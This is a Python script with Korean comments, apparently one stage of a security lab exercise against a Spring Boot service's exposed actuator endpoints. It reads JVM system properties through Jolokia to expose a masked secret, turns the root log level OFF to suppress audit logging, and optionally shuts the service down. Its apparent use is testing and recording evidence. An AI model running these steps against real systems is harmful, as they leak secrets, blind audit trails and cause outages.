#!/usr/bin/env python3
"""4단계 - 설정 변경·서비스 중단 시도: jolokia, loggers, shutdown.

 - /actuator/jolokia : JMX 로 시스템 속성을 읽는다. env 에서 ****** 로 가려진 값이 시스템 속성이면 그대로 보인다.
 - /actuator/loggers : 로그 레벨을 바꾼다. ROOT 를 OFF 로 끄면 애플리케이션 감사 로그가 사라진다
                       (Tomcat access log 는 별도 경로라 계속 남는다). 다시 INFO 로 되돌린다.
 - /actuator/shutdown: 서비스를 내린다. 파드는 재시작된다.

사용: python3 08_jolokia_loggers_shutdown.py            jolokia·loggers 까지만
      python3 08_jolokia_loggers_shutdown.py --shutdown  마지막에 shutdown 까지 실행
"""
import sys

import labhttp as L

STAGE = "4-jolokia-loggers-shutdown"
MEMBER = "module-svc-member"


def audit_probe(note):
    """감사 로그(AUDIT) 한 줄이 남는지 확인하는 용도의 무해한 요청."""
    return L.request("GET", L.url(f"{MEMBER}/actuator/info"), stage=STAGE, note=note)


def main():
    L.log("=== 4단계: jolokia / loggers / shutdown ===")
    evidence = {}

    # ── jolokia: 시스템 속성 읽기 ──
    L.log("--- jolokia ---")
    row, payload = L.request("GET", L.url(f"{MEMBER}/actuator/jolokia"), stage=STAGE, note="jolokia version")
    evidence["jolokia_version_status"] = row["status"]
    L.log(f"GET /{MEMBER}/actuator/jolokia -> {row['status']}  {payload[:120].decode('utf-8', 'replace')}")
    row, payload = L.request("GET", L.url(f"{MEMBER}/actuator/jolokia/read/java.lang:type=Runtime/SystemProperties"),
                             stage=STAGE, note="jolokia read system properties")
    evidence["jolokia_read_status"] = row["status"]
    leaked = b"LAB-ONLY-API-KEY" in payload
    evidence["jolokia_leaks_system_property_secret"] = leaked
    L.log(f"GET .../read/java.lang:type=Runtime/SystemProperties -> {row['status']} "
          f"({row['resp_bytes']} B), 시스템 속성 비밀값 노출: {leaked}")
    L.save("responses/jolokia-system-properties.json", payload)

    # ── loggers: 로그 레벨 변경 ──
    L.log("--- loggers ---")
    row, payload = L.request("GET", L.url(f"{MEMBER}/actuator/loggers"), stage=STAGE, note="list loggers")
    evidence["loggers_status"] = row["status"]
    L.log(f"GET /{MEMBER}/actuator/loggers -> {row['status']} ({row['resp_bytes']} B)")
    for level in ("DEBUG", "OFF", "INFO"):
        row, _ = L.request("POST", L.url(f"{MEMBER}/actuator/loggers/ROOT"), body={"configuredLevel": level},
                           stage=STAGE, note=f"set ROOT log level to {level}")
        L.log(f"POST /{MEMBER}/actuator/loggers/ROOT {{configuredLevel:{level}}} -> {row['status']}")
        # 바로 뒤에 무해한 요청을 보내, 그 요청이 서버 로그에 남는지/안 남는지의 대조 근거로 삼는다.
        row, _ = audit_probe(f"probe after ROOT={level}")
        L.log(f"  → 대조 요청 GET /{MEMBER}/actuator/info -> {row['status']}")

    # ── shutdown ──
    if "--shutdown" in sys.argv[1:]:
        L.log("--- shutdown ---")
        row, payload = L.request("POST", L.url(f"{MEMBER}/actuator/shutdown"), stage="4-shutdown",
                                 note="POST shutdown", timeout=20)
        evidence["shutdown_status"] = row["status"]
        L.log(f"POST /{MEMBER}/actuator/shutdown -> {row['status']}  "
              f"{payload.decode('utf-8', 'replace')[:120]}")
        L.save("shutdown.json", {"status": row["status"], "body": payload.decode("utf-8", "replace")})
    else:
        L.log("shutdown 은 건너뛰었습니다 (--shutdown 을 주면 실행)")

    L.save("jolokia-loggers.json", evidence)
    L.log("저장: jolokia-loggers.json")


if __name__ == "__main__":
    main()
